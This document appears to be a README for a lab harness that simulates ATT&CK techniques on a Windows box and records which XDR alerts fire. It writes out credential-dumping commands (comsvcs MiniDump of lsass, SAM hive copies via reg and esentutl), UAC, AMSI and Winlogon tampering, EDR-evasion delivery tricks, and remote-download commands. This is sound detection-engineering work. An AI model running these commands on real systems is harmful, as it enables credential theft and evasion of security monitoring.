Those exact names are now the leading `expected_alerts` entries for the techniques that alerted. Two scoring cautions: the alert name carries a **variable numeric suffix** (`Script Engine Activity - 2648924857`), so match on the prefix; and — verified on the 2026-11-25 run — the **"Script Engine Activity"** alerts this box produces are the **executor's own wrapper**, `cmd /c powershell -NoProfile -File C:\Users\Public\xdr_<hash>.ps1` (technique `T1059.001`, `initiator_cmd` shows the `xdr_*.ps1` path), one or more per step. They are harness noise, **not** a cscript/T1059.005 detection: a 24-hour query for `mitre_attack_technique contains "T1059.005"` on this host returned zero rows. Score a story by its payload's own process/technique, not by host + time window.

**Second run, 2026-11-25 (`xdr_exec_proxy2`).** Preflight green, prevention probe clean, all six steps executed and cleaned up (`wmic_process_create`, `mavinject_inject`, `installutil_proxy`, `regasm_proxy`, `masquerade_copy`). Attribution:

| Payload | Alert observed |
|---|---|
| `mavinject_inject` (T1218.013) | HIGH **"Evasion Technique - 1720575843"** — says *"Process injection attempt by the Microsoft Application Virtualization utility (mavinject.exe) into another process"*; maps to `T1055` + `T1218.013` |
| `masquerade_copy` (T1036.005) | MEDIUM **"Execution of significantly renamed lolbin"** — names `logsim-<tag>-svchost.exe`, same hash as `cmd.exe`; maps to `T1036.003` |
| `wmic_process_create` (T1047) | **no alert on the story run** — the first version passed `cmd.exe /c "<bat>"` as one token with an embedded `/c`, which `wmic` read as a *verb switch* (`Invalid Verb Switch`, rc 44506) and never created the child. Fixed; a standalone confirmation run then produced LOW **"WmiPrvSe.exe Rare Child Command Line"** (from a `notepad.exe` child in the probe, not the final batch child). |
| `installutil_proxy` (T1218.004) | **no alert — but the payload had not run.** Follow-up with the agent out of the way (2026-11-26) showed `compiled=false`: csc was invoked with `/target:exe` on a class with no `Main` (CS5001). Fixed to `/target:library`; it now compiles, runs and creates its marker. **Re-run 2026-11-30 with the agent on:** it compiles and executes, but still produces no InstallUtil-specific analytic — treat T1218.004 as a gap. |
| `regasm_proxy` (T1218.009) | **no alert — and the payload had not run either.** `[Guid("{…}")]` is rejected by csc (CS0647, braces not allowed); the source now gets the brace-less form while the registry key keeps the braces. Compiles and invokes `ComRegisterFunction` now. **Re-run 2026-11-30:** executes, no RegAsm-specific analytic — treat T1218.009 as a gap. |

So the earlier "detection gap" call for T1218.004/T1218.009 was **wrong**: nothing executed. This is exactly why the payload reports `compiled`/`marker_created` and not just `executed` — a silent compile failure must not be scored as a detector miss. `silent_process_exit` is a partial case: the registry half is real and scored ("Manipulation of the MonitorProcess Registry key"), but the kernel never raised the silent-exit notification on this Win10 19045 box even for a self-exiting child (`whoami`, `ping`), so the monitor-process launch is unverified and the payload now says "configured", not "ran".

**Third run, 2026-11-25 (`xdr_persist_events`).** All five steps OK and cleaned up. Every Tranche-2 persistence payload scored, each with a distinct analytic:

| Payload | Alert observed |
|---|---|
| `schtasks_persist` (T1053.005) | LOW **"Uncommon local scheduled task created"** |
| `local_account_add` (T1136.001) | LOW **"Uncommon net localgroup administrators command execution"** — the privileged-group add, not the `net user /add` |
| `silent_process_exit` (T1546.012) | MEDIUM **"Manipulation of the MonitorProcess Registry key"** |
| `bits_job` (T1197) | MEDIUM **"Bitsadmin.exe persistence using command-line callback"** |

`local_account_add` is deliberately one step (create **and** add to `Administrators`) because that group-add is what this tenant scores; cleanup removes both. The `silent_process_exit` payload sets both `SilentProcessExit\MonitorProcess` and `GlobalFlag=0x200` — the analytic keys on the `MonitorProcess` value, so the `GlobalFlag` half is not required for the alert but is what makes the exit actually run the monitor.

**Fourth run, 2026-11-25 (`xdr_file_evasion`).** All six steps OK; `auditpol` and `bcdedit` reverted inside their payload, `pktmon`/`certutil` cleanup removed their files, EICAR was left for analysis. One alert:

| Payload | Alert observed |
|---|---|
| `eicar_drop` (T1204.002) | HIGH **"File Drop - 3732557733"** — the inert EICAR write; the agent did **not** quarantine it (Defender RTP is off on this box), so this is a file-write detection, not a malware verdict |
| `auditpol_disable` (T1562.002) | **no alert** |
| `bcdedit_recovery` (T1490) | **no alert** (recovery was disabled and re-enabled within ~2 s, then read back as `Yes`) |
| `pktmon_capture` (T1040) | **no alert** |
| `certutil_urlcache` (T1105) | **no alert** — `certutil -urlcache -f` did not score; the tenant's certutil analytic fires on `-decode`/`-encode` (see `certutil_decode`), not a plain download |

So T1040/T1490/T1562.002(Logon-auditpol)/T1105 are **gaps on this tenant as configured**. A plain `certutil -urlcache` is not the same detection as `certutil -decode`; do not conflate them in a scorecard.

**Fifth run, 2026-11-25 (`xdr_staged_tools`).** All five staged tools present in `C:\ProgramData\LogSim` and all five steps OK; `PSEXESVC`, the scratch dirs and the archive were removed in cleanup.

| Payload | Alert observed |
|---|---|
| `psexec_local` (T1569.002) | LOW **"PsExec was executed with a suspicious command line by a LOLBIN"** (`target = PsExec64.exe` from `C:\ProgramData\LogSim`) and LOW **"Elevation to SYSTEM via service creation"** (says PsExec64 created `PSEXESVC`) |
| `winpeas_recon` (T1082) | LOW **"Rare binary connected to a rare external host"** — winPEAS phoned home to `tools.hacktricks.wiki`; this is winPEAS-specific, so it is set on the **step**, not on the shared T1082 catalog row |
| `nmap_scan` (T1046) | **no alert** — a localhost-only connect scan does not trip the network "Suspicious port scan" analytic; that needs a sweep across hosts/ports |
| `archive_collected` (T1560.001) | **no alert** |
| `plink_auth` (T1021.004) | **no alert** — `plink -batch` to `127.0.0.1:22` (nothing listening) produced no scored network event |

Staging notes: `nmap` is staged as a portable **tree** at `C:\ProgramData\LogSim\nmap\nmap.exe` (a lone `nmap.exe` copied out of the zip fails to start with `STATUS_DLL_NOT_FOUND`, 0xC0000135); `PsExec64`, `7zr`, `plink` and `winPEASx64` are single files. The `Stage-ExtraTools` `dir` branch and the 7.92 zip URL are the fixes that came out of the first staging attempt (the 7.95 zip is 404 — nmap ships only a setup.exe after 7.92).

**Sixth run, 2026-11-30 (`xdr_exec_proxy2`, agent re-enabled).** All six steps OK and cleaned up. The re-run confirms the .NET payloads execute and settles their verdicts:

| Payload | Alert observed |
|---|---|
| `mavinject_inject` (T1218.013) | HIGH **"Evasion Technique - 1720575843"** — same analytic as the second run |
| `masquerade_copy` (T1036.005) | MEDIUM **"Execution of significantly renamed lolbin"** — same as the second run |
| `wmic_process_create` (T1047) | **no alert on the story run** again; the child ran. The `WmiPrvSe.exe Rare Child Command Line` analytic seen earlier needs a different child/context. |
| `installutil_proxy` (T1218.004) | **no InstallUtil-specific alert** — compiled and ran (`compiled:true`, marker), but the only analytic near it was the shared MEDIUM **"Possible malicious .NET compilation started by a commonly abused process"** (T1027.004) from the `csc` half |
| `regasm_proxy` (T1218.009) | **no RegAsm-specific alert** — same shared compilation analytic |

**Harness-noise caveat (second confirmed source).** The executor stages each built-in step with its own `cmd /c certutil -f -decode C:\Users\Public\xdr_<hash>.b64 C:\Users\Public\xdr_<hash>.ps1`. That can raise MEDIUM **"Encoded information using Windows certificate management tool"** (T1140/T1027.013) even when the step has nothing to do with `certutil`. Attribute it by `initiator_cmd`: a `xdr_*.b64` source is the harness; a `logsim-*.b64` source is the `certutil_decode` payload. Score a story by its payload's own process/technique, not by host + time window.

### Tranche 4 — credential access and indirect execution (`activities.py`)

Four detector gaps that no earlier story reached, run as the `xdr_cred_proxy` story:

| Payload | Technique | What it does |
|---|---|---|
| `sam_hive_dump` *(existing builtin)* | T1003.002 | `reg.exe save` of SAM/SYSTEM/SECURITY, deleted immediately |
| `esentutl_copy` | T1003.003 | `esentutl /y /vss` copies the **live SAM hive** through VSS (the `ntds.dit` analogue on a workstation); if the hive copy is refused it falls back to a scratch `.edb` |
| `msdt_diag` | T1218 | `msdt.exe -id PCWDiagnostic -skip yes` launches a diagnostic package (signed-binary proxy) |
| `pcalua_forfiles` | T1202 | `pcalua.exe -a cmd.exe -c …` and `forfiles /c "cmd /c …"` each run a child |

Notes:

- T1003.002 already existed as `sam_hive_dump` in `payloads.py` (`xdr_cred_theft`); Tranche 4 **reuses** it rather than shipping a second `reg save` payload that would trip the same analytic.
- **MSDT has no dedicated ATT&CK sub-technique** — `T1218.007` is Msiexec, not MSDT. The step maps to the parent `T1218` (System Binary Proxy Execution) to stay accurate.
- `esentutl /y /vss` now points at `C:\Windows\System32\config\SAM` (the workstation analogue of `ntds.dit`) and reports `copied:true` plus the byte count; on a domain controller the same payload could point at `C:\Windows\NTDS\ntds.dit`. A refused hive copy falls back to a scratch `.edb` and reports `fallback_copied`, so a blocked copy is never silently scored as a detector miss.
- `forfiles` requires the whole child command (`cmd /c …`) inside its `/c` string; a bare `/c …` is executed as a program name and fails ("The system cannot find the file specified").
- `msdt` may stay running (a diagnostic UI); the payload waits 8 s, records `exited`, then kills it. No artifacts are left, so its cleanup is a no-op.
- Box instrumentation applied 2026-11-26 for event-driven attribution: Security log **1 GB**, **Process Creation (4688) success+failure with command line**, and **PowerShell script-block logging** enabled. These are persistent lab settings, not per-run artifacts.

**Live run, 2026-11-30 (`xdr_cred_proxy`).** All five steps OK, cleanup rc=0. The hive dump is the strongest detector in the whole module so far:

| Payload | Alert observed |
|---|---|
| `sam_hive_dump` (T1003.002) | LOW **"Dumping Registry hives with passwords"** (T1003); HIGH **"Uncommon sensitive registry hive dump by reg.exe lolbin process which was executed by rare causality process"** (once each for SAM and SECURITY); HIGH **"Credential Gathering - 238881747"**; HIGH **"SYNC - Credential Gathering - 1082701410"** (twice) |
| `pcalua_forfiles` (T1202) | MEDIUM **"Indirect command execution using the Program Compatibility Assistant"** (`target = pcalua.exe`); `forfiles` produced no distinct alert |
| `esentutl_copy` (T1003.003) | **no alert on the first run** — the scratch `.edb` copy ran. Retargeted at the live SAM hive and re-probed 2026-12-03: `copied:true` (65,536 bytes) and **four HIGH alerts** — "Uncommon filesystem registry SAM hive access by a lolbin actor in a shadow copy folder", "Uncommon creation or access operation of sensitive shadow copy by a high-risk process", and two "Credential Gathering Protection" analytics (T1003.002). The earlier gap was the target file, not the detector. |
| `msdt_diag` (T1218) | **no alert** — `msdt.exe` launched (PID recorded), no analytic |

The five observed names now lead the T1003.002 `expected_alerts`; T1202 leads with the pcalua analytic; T1003.003 leads with the SAM/shadow-copy names. Keep T1218 (MSDT) as a documented gap rather than promising a name.

### Tranche 5 — service execution, signed-binary proxy, Winlogon persistence (`activities.py`)

Four more detector classes, run as the `xdr_service_proxy` story:

| Payload | Technique | What it does |
|---|---|---|
| `sc_service_exec` | T1543.003 | `sc.exe create` a LocalSystem service whose `binPath` runs a batch marker, `sc start`, verify the marker, then `sc stop` / `sc delete` |
| `odbcconf_regsvr` | T1218.008 | `odbcconf /s /a {REGSVR C:\Windows\System32\scrrun.dll}` invokes `DllRegisterServer` through a signed Microsoft binary |
| `msiexec_web` | T1218.007 | `msiexec /q /i http://example.com/logsim-<tag>.msi` attempts a remote install (the attempt is the telemetry; the package is not a valid MSI) |
| `winlogon_shell` | T1547.004 | Points Winlogon `Shell` and `Userinit` at marker commands, reads them back, then restores both values from a saved copy |

Notes:

- `sc create` already existed as `new_service` (used by `xdr_persistence_sweep`), but it only creates. `sc_service_exec` adds **start + marker verification**, which is what produces the service-execution telemetry. It is a separate payload so the older story keeps its create-only semantics.
- **`odbcconf` must be run with `/s`.** Without it the process opens a modal error dialog and never returns in session 0 — the first live run blocked for 15 minutes until the process was killed. With `/s` it exits in ~2 s. `scrrun.dll` is registered in place (idempotent); registering a copy would repoint the system CLSIDs at a file the cleanup deletes. The payload reports `invoked`, `rc` and `registered` separately, because the analytic keys on the invocation, not on a successful registration.
- `msiexec /i <http URL>` is deliberately not backed by a real MSI: the URL returns a non-MSI body, msiexec exits with `1619` (package could not be opened), and the remote-install command line is still the detection. Nothing is installed, so cleanup is a no-op.
- Winlogon `Shell`/`Userinit` are restored **twice**: immediately inside `execute` (the box never stays in the modified state) and again in `cleanup` from a `.prev` JSON file, which also preserves the original value kind (`String` vs `ExpandString`) without expanding `%…%`. If either restore fails the judge says so loudly instead of reporting a clean run.

**Live run, 2026-12-03 (`xdr_service_proxy`).** All five steps OK and cleaned up; the Winlogon values were byte-identical to baseline afterwards:

| Payload | Alert observed |
|---|---|
| `sc_service_exec` (T1543.003) | LOW **"LOLBIN process executed with a high integrity level"** (`initiator_cmd = sc.exe start logsim-…-svc`, target `cmd.exe`); LOW **"Multiple alerts of different MITRE tactics were seen"**. No separate "service created" name fired. |
| `odbcconf_regsvr` (T1218.008) | HIGH **"Uncommon execution of ODBCConf to load dll directly"** and HIGH **"Evasion Technique - 3048798454"** — both fired while the process was still blocked on the dialog, confirming the analytic is command-line driven |
| `msiexec_web` (T1218.007) | HIGH **"Malicious Installer - 2216858168"** (msiexec exit `1619`) |
| `winlogon_shell` (T1547.004) | HIGH **"Malicious Registry Operation - 3774858619"** — the analytic names `Userinit` specifically |

All four observed names now lead their catalog rows. The odbcconf payload was re-probed on its own after the `/s` fix (2 s, `invoked:true`, `rc:-10`, `registered:false`) to confirm it no longer stalls.

### Tranche 6 — LSASS via comsvcs and AMSI bypass (`activities.py`)

Two more builtins, run as the `xdr_comsvcs_lsass` and `xdr_amsi_bypass` stories:

| Payload | Technique | What it does |
|---|---|---|
| `comsvcs_minidump` | T1003.001 | Finds `lsass.exe`, runs `rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <pid> <dump> full` through `cmd.exe` (child output to NUL), waits for **process exit** (not file creation), records the dump size, then deletes the dump. Cleanup deletes it again. |
| `amsi_bypass` | T1562.001 | Writes a base64 wrapper, registers a one-shot **SYSTEM scheduled task**, and runs it so the child patches `AmsiUtils.amsiInitFailed` outside the WinRM process tree. The wrapper marks "ran" before the encoded child, so the payload reports whether the child started (the agent kills it at the patch) or never launched. Cleanup deletes the task and wrapper. |

Notes:

- The comsvcs command already ran as Atomic T1003.001 test 2 inside `xdr_ransomware`/`xdr_intrusion`; this makes it a first-class payload with its own judge and cleanup, and removes the Atomic dependency for that detector.
- The comsvcs wait loop must key on **process exit**. `comsvcs` creates the dump at 0 bytes before writing, so a `Test-Path` break killed `rundll32` mid-dump and always left an empty file.
- `rundll32` is launched through `cmd /c … >nul 2>&1`: a bare `Start-Process` child inherits the WinRM stdout handle, and `run_ps` then never sees EOF even after the script finishes.
- **AMSI must run outside the WinRM tree.** Patching `AmsiUtils.amsiInitFailed` works (`before=False → after=True`), but the agent terminates any process tree that runs it and the WinRM call returns `rc=3225419877` (`0xC0400005`) with no stdout — direct patch, `.ps1` child, `-EncodedCommand` child and fire-and-forget child all lost the result. The parent script now contains only the **base64** child (so it is not statically matched), and Task Scheduler starts the child detached; the parent survives and reports. The child is still killed at the patch, which is the detection.
- The detached task adds a LOW **"Uncommon local scheduled task created"** (T1053) alert alongside the bypass alert. It is a side effect of the delivery, not a separate story step.

**Live run, 2026-12-03 (`xdr_comsvcs_lsass`).** Both steps OK, dump 77,895 bytes then deleted, cleanup rc=0. Observed:

| Payload | Alert observed |
|---|---|
| `comsvcs_minidump` (T1003.001) | HIGH **"Memory dumping with comsvcs.dll"** (T1003/T1003.001; one row target `cmd.exe`, one target `rundll32.exe`); HIGH **"Credential Gathering Protection - 446170513"** (T1003.001, LSASS suspend); MEDIUM **"LSASS dump file written to disk"** (T1003) |

All three names are in the T1003.001 `expected_alerts` (the comsvcs name is now explicit).

**Live run, 2026-12-03 (`xdr_amsi_bypass`).** Both steps OK; the wrapper ran, the child was terminated at the patch, cleanup rc=0. Observed:

| Payload | Alert observed |
|---|---|
| `amsi_bypass` (T1562.001) | HIGH **"Protection Against Security Measures Bypass Techniques - 4026899145"** and **"- 155172943"** (tagged T1059.001, description "Suspicious script engine activity", initiator `cmd.exe /c …logsim-<tag>-scan.cmd`); LOW **"Uncommon local scheduled task created"** (T1053) from the detached task |

The bypass name now leads the T1562.001 `expected_alerts`. Its technique tag is T1059.001, so the scorecard matches the row **by name** rather than by MITRE id — the generic descriptor is why the name is the only reliable needle.

### Atomic-test-backed stages (vetted, by test number)

For techniques better served by a community-reviewed test than a bespoke payload, a story step just references an **Atomic Red Team** test by pinned number (`_wa("T1548.002", "4")`); the executor runs `Invoke-AtomicTest` on the box. Nothing offensive is authored here — the technique content is Atomic's, installed by the Kickstarter, and prereqs resolve **only** for the pinned test number (so the heavier variants' downloads, e.g. the UACME/WinPwn tests under T1548.002, are never pulled).

`xdr_privesc` fills **Privilege Escalation** (no other story covered it), as a priv-esc → evasion → foothold chain of three vetted, non-destructive, self-contained, cleanup-capable tests:

| Step | Atomic test | What it does |
|---|---|---|
| Privilege Escalation | **T1548.002-4** | Bypass UAC via Fodhelper (PowerShell) — HKCU `ms-settings` hijack; cleanup deletes the key |
| Defense Evasion | **T1036.003-7** | Masquerading — copy `cmd.exe` to `%TEMP%\svchost.exe`, run it, stop it; cleanup removes the copy |
| Persistence | **T1136.001-4** | Create a local user via `net.exe`; cleanup deletes the account |

Each pinned test was chosen because it is Windows, has Atomic cleanup, and needs no remote download.

`xdr_lolbin` adds two more Atomic-backed stages (Execution + Defense Evasion):

| Step | Atomic test | What it does |
|---|---|---|
| Execution | **T1047-5** | WMI Execute Local Process — `wmic process call create notepad.exe`; cleanup ends the process |
| Defense Evasion | **T1197-1** | Bitsadmin Download — `bitsadmin /transfer` creates a BITS job that fetches a benign Atomic-repo markdown (not executed); cleanup deletes the file |

The BITS job's download target is a benign public markdown; a failed fetch is non-fatal since the BITS **job creation** is the telemetry. `wmic` is present on this Windows 10 box (note: Microsoft deprecates it and disables it by default on Windows 11 24H2+).

(A firewall-tamper stage, T1562.004, was left out of the Atomic-backed set: its Atomic definition 404'd on both the raw and HTML paths at build time, so no test number is pinned rather than guess one. The `xdr_evasion2` story covers T1562.004 with the `firewall_disable` builtin instead.)

### Story check (offline)

`validate.py` checks every story against the repo before anything fires. It doesn't need a tenant or the box.

- **Errors:**
  - a network `module` that matches no module `NAME`
  - an `event` that the named module never emits
  - a step with no ATT&CK technique id
  - malformed `test_numbers`

  A YAML story with errors is **not registered**. The loader prints why. A run of an invalid story aborts before it connects to the box.
- **Warnings:**
  - a technique outside the validated palette
  - a correlation rule name that is missing from `XSIAM imports/rule_ids.json`

  The story still runs. The console's story picker shows the warnings.

### Network vendors: Palo Alto NGFW by default

Every story step's network signal has a **Palo Alto Networks NGFW** rendering, and PAN is the only network vendor sent by default. Infoblox, Zscaler, Cisco Firepower, Check Point and Fortinet are opt-in per run. Tick them under **Network logs** in the console, or send `network_vendors: [...]` with the module names. Unselected vendors' events are skipped, counted in `summary.vendors_skipped`, and left out of the scorecard. The Infoblox DHCP identity anchor is an Infoblox log, so it follows the Infoblox box. The Windows logon anchor is always sent.

The PAN events are derived from each step's other-vendor events (`stories.PANW_EQUIVALENT`, applied in `_annotate`, so YAML stories get them too). A step that already lists PAN events keeps its own.

| Other-vendor event | PAN NGFW event | Detector it is built for |
|---|---|---|
| `C2_BEACON`, `web_c2_beacon`, `C2_EGRESS` | `xdr_c2_beacon`: 10–16 HTTPS callbacks with URL records to the run's C2 domain | none in one run (not scored) |
| `DNS_TUNNEL` | `dns_tunnel_pattern` | none (qname entropy isn't in CEF traffic) |
| `port_scan` | `port_scan` | Suspicious port scan |
| `smb_share_enumeration`, `smb_new_host_lateral`, `smb_rare_file_transfer` | `rare_smb` | Rare SMB session to a remote host |
| `rdp_lateral` | `rare_rdp` | Rare RDP session to a remote host |
| `data_exfil` | `large_upload_https` | Large Upload (HTTPS) |
| `large_download`, `sandbox_threat` | `xdr_web_download`: the exact URL a builtin payload fetched (e.g. the WildFire test PE over HTTP/80), else a large binary | none (not scored) |
| `reverse_ssh_tunnel` | `unusual_ssh_external` | Unusual SSH activity with tunnel characteristics to external destination |

In `panw_ngfw.py`, an orchestrated call pins the actor (`session_context["_xdr_actor"]`), so every PAN generator emits from the box's internal IP, user and host. The firewall logs the pre-NAT client. `xdr_c2_beacon` and `xdr_web_download` are orchestration-only and never drawn in ambient generation.

Scoring: one alert counts for at most one detection row. The most specific row (longest name) claims it first, so a single "Suspicious port scan" alert can't satisfy both PAN's row and Zscaler's "Port Scan".

### Fresh C2 domain per run (default on)

The shipped C2 correlation rules suppress repeats for 1 hour, keyed on source IP plus domain. Every run fires from the same box IP, so rerunning a story within the hour silences those rules: the logs arrive, but no alert fires. On 2026-11-18, Check Point, Fortinet and Infoblox stayed silent on a rerun 33 minutes later.

By default each run therefore adds a 4-character random tag to every story domain, for example `update-check-svc.net` → `update-check-svc-k3f9.net`. The tag goes into step params, technique input args and network contexts. Distinct domains stay distinct. The mapping is saved as `summary.run_domains`, and the scorecard uses it to recognise the run's alerts, including on a later Re-score.

To turn it off, untick **Fresh C2 domain each run** in the console, or send `fresh_domains: false`. Setting a domain override also turns it off.

### Scorecard read-back

- **Sources:** the analytics and correlation sources (`XDR Analytics`, `XDR Analytics BIOC`, `Correlation`) plus the agent sources (`XDR Agent`, `XDR BIOC`, `XDR IOC`). The box's own Cortex detections arrive as `XDR Agent`.
- **Only the run's alerts count.** An expected detection is matched only by an alert that carries one of the run's markers (listed under "Also fired for this run" below). A same-named alert from background traffic or another host is shown on the missed row as "did fire, but not for this run" and is not counted.
- **Endpoint rows match by technique:** the step's ATT&CK id is compared with the alert's `mitre_technique_id_and_name` tags. A tag of the same technique, its parent, or one of its sub-techniques counts. The step's name fragments are only a fallback.
- **Fetch size:** alerts are fetched newest first, 30 per minute of window, between 300 and 3,000. When the cap is hit, the scorecard flags it as `truncated`, because the run's earliest alerts may have been cut off.
- **Window:** from the run's `started_at`, minus 5 minutes, to now, with a minimum of 15 minutes. It is recomputed whenever the scorecard is pulled, so a later **Re-score** still reaches the run's first alerts.
- **Also fired for this run:** alerts that no expectation claimed, but that carry one of the run's own markers. The markers are:
  - the box user (`user`, `DOMAIN\user`, `user@…`)
  - the box host's short name
  - the box's internal IP
  - a domain the run used

  The egress IP is deliberately not a marker: it is the office's shared NAT address, so background traffic carries it too.
- **Cases:** every alert from `get_alerts_multi_events` carries its `case_id`. The scorecard judges whether the run landed in one case from those ids. It falls back to the user/host incident lookup only when no run alert has a case yet. Detected alerts with no `case_id` are listed separately. Those alerts were not grouped into any case, and in a 2026-11-18 sample of this tenant they were all low severity.
- **Console links:** case numbers and alert names open the item in the Cortex console in a new tab: cases at `/case?caseid=<case id>`, alerts at `/issue-view/<alert id>`. Repeated "also fired" alerts get a numbered link per alert (up to 10). The console address is `XSIAM_API_BASE` without `api-`, or `XSIAM_CONSOLE_URL` when set. Scorecards saved before this change show plain ids until re-scored.

## The Kickstarter (console-generated one-shot installer)

`modules/xdr_orchestration/kickstarter.py` renders a self-contained PowerShell script from the running console's own values (its IP/URL, a scoped token, exactly the atomics the stories need, and the builtin-payload tooling they need). Download it from the tab's **Generate workstation installer** button or `GET /api/v1/attack/kickstarter`. Run it **elevated** on a bare box and it: enables WinRM (firewall scoped to the console IP + `LocalAccountTokenFilterPolicy`), installs Invoke-AtomicRedTeam + the story prereqs **unattended** (NuGet/PSGallery/powershell-yaml pre-satisfied), **stages builtin-payload tooling** (currently ProcDump plus the Tranche-3 hacktools — `PsExec64`, `nmap`, `7zr`, `plink`, `winPEASx64` — into `C:\ProgramData\LogSim`, staged only when a story in the live manifest names the payload), verifies the Cortex agent, self-checks (mirrors preflight), checks outbound connectivity for the run-time download stages, and phones home readiness to `/api/v1/attack/register`. Idempotent; ships with `-Uninstall` (which also removes the staged tools). Lab-only, watermarked.

**What the box needs for each stage, and who provides it:** the Atomic steps use Invoke-AtomicRedTeam + `-GetPrereqs` (installed). `procdump_lsass` needs ProcDump — **staged** by the Kickstarter (`all_builtin_payloads()` tells it which tools to stage), and the payload copies the staged copy at run time, falling back to a live download from `live.sysinternals.com` if the box was not kickstarted. `squiblydoo` (regsvr32 + scrobj.dll) and `vss_shadow_delete` (vssadmin) use **built-in Windows binaries** — nothing to download. The admin's full token for LSASS access (SeDebugPrivilege) comes from `LocalAccountTokenFilterPolicy=1`. The only stage that cannot be pre-staged is `wildfire_pe`: it must download a **fresh-hash** test PE from `wildfire.paloaltonetworks.com` (plain HTTP) every run, so the Kickstarter instead verifies that host is reachable (warn-only — not every run uses it).

### Run once: self-heal + live manifest

The Kickstarter is built so a **single run sticks** — you should not have to regenerate or re-run it as stories grow or the box drifts.

- **Self-heal scheduled task.** The first run copies the script to `C:\ProgramData\LogSim\logsim-kickstarter.ps1` and registers a task **`LogSim XDR Self-Heal`** (at boot + daily 03:00, as `SYSTEM`) that re-runs it in **`-Refresh`** mode. Refresh re-asserts WinRM + the scoped firewall rule + `LocalAccountTokenFilterPolicy`, so a reboot or GPO sweep can't leave the box red, and ensures Atomic is present. It's idempotent; you can also run `-Refresh` by hand.
- **Live provisioning manifest.** Each refresh fetches `GET /api/v1/attack/kickstarter/manifest` — the exact Atomic **tests** (`all_atomic_tests()` → each technique with its *pinned* test numbers) and builtin-payload tools (`all_builtin_payloads()`) any registered story needs, computed live from the registry — and installs/stages whatever is **missing** (`-GetPrereqs` is idempotent; tools are staged only when absent). **Add a story later and the box provisions it on its next refresh**, no regenerate, no re-run. If the console is unreachable the refresh falls back to the test/tool list baked into the script at generation time, so an offline box still provisions what it shipped with.
- **Prereqs are scoped to the pinned tests.** The box runs `Invoke-AtomicTest <id> -TestNumbers <n> -GetPrereqs`, never per-technique. This matters: resolving a whole technique makes Atomic try to satisfy *every* test under it, including cloud tests whose prereqs pull the **retired AzureAD module** and LSASS tests whose prereqs download **Process Hacker from a SourceForge mirror** — both of which fail with "failed to meet prerequisites" and neither of which our stories use (the LSASS step is comsvcs.dll, test 2). Scoping to the pinned tests means those downloads are never attempted.
- **Inventory reporting folded in.** Every install and refresh POSTs to `/api/v1/attack/register` not just the PASS/FAIL self-check but an `inventory` (Atomic installed, techniques provisioned, which tools are staged, token policy, whether the self-heal task exists, and the manifest source + mode), so the console's readiness view shows exactly what each box has.
- **Rollback.** `-Uninstall` removes the self-heal task, the staged tools (`C:\ProgramData\LogSim`), WinRM/firewall/token config, and the atomics.

A new tool-based stage added later just needs its staging branch in the Kickstarter's `Stage-Tools` function; the manifest already carries its payload name, so kickstarted boxes stage it automatically on their next refresh.

### Extra lab tools (staged, not auto-fired)

Beyond the tools a stage needs, the Kickstarter stages a short list of **extra lab tools** — present on the box for an operator (or a future stage) to call, but not fired by any current stage. It's defined by `kickstarter.EXTRA_TOOLS`, served in the manifest as `extra_tools`, staged by `Stage-ExtraTools`, reported in the inventory, and removed by `-Uninstall` with the rest of `C:\ProgramData\LogSim`.

- **Process Hacker** (`ProcessHacker.exe`). A process/credential-inspection hacktool with no clean headless CLI, so it's staged for **manual** use (e.g. dumping lsass by hand in a demo, which the Cortex agent flags) and as a ready dependency for a future Process-Hacker stage — it is **not** auto-fired. It's pulled from `downloads.sourceforge.net` (SourceForge's mirror **redirector**, which picks a healthy mirror — deliberately not a single pinned mirror host like the `versaweb.dl.sourceforge.net` that fails DNS), the `processhacker-2.39-bin.zip` is expanded, and the x64 `ProcessHacker.exe` is copied into `C:\ProgramData\LogSim`. Staging is idempotent and non-fatal; on a prevention-mode box the agent may quarantine it on write (in which case it just isn't staged).

Adding another lab tool is one entry in `EXTRA_TOOLS` (name, on-disk file, URL, and — for a `.zip` — the member to extract); kickstarted boxes stage it on their next refresh with no regenerate.

## Roadmap

- **Phase 1 (done):** `connection.py` ✅ → `executor.py` (WinRMAtomic + DryRun) → one reference story → `orchestrator.py`; `/api/v1/attack/*` routes.
- **Phase 4 (done):** 34 stories, 70 builtin payloads, 73 catalogued techniques. The 25 original advanced activities plus the 28 Tranche 2/3/4/5/6 payloads in `activities.py` use only built-in Windows binaries apart from the five Tranche-3 hacktools, which the Kickstarter stages into `C:\ProgramData\LogSim`; the manifest lists every payload like any other builtin.
- **Phase 2:** data-driven story files, closed-loop incident pull-back, tighter time alignment, MCP tools, the Kickstarter installer.
- **Phase 3:** more executors (Caldera, SSH/Kali), multi-host lateral-movement stories — see the design note [Two-Agent Lateral Movement](xdr-two-agent-lateral-design.md) for the seams a real A→B pivot between two differently-named Cortex-agent boxes would need.
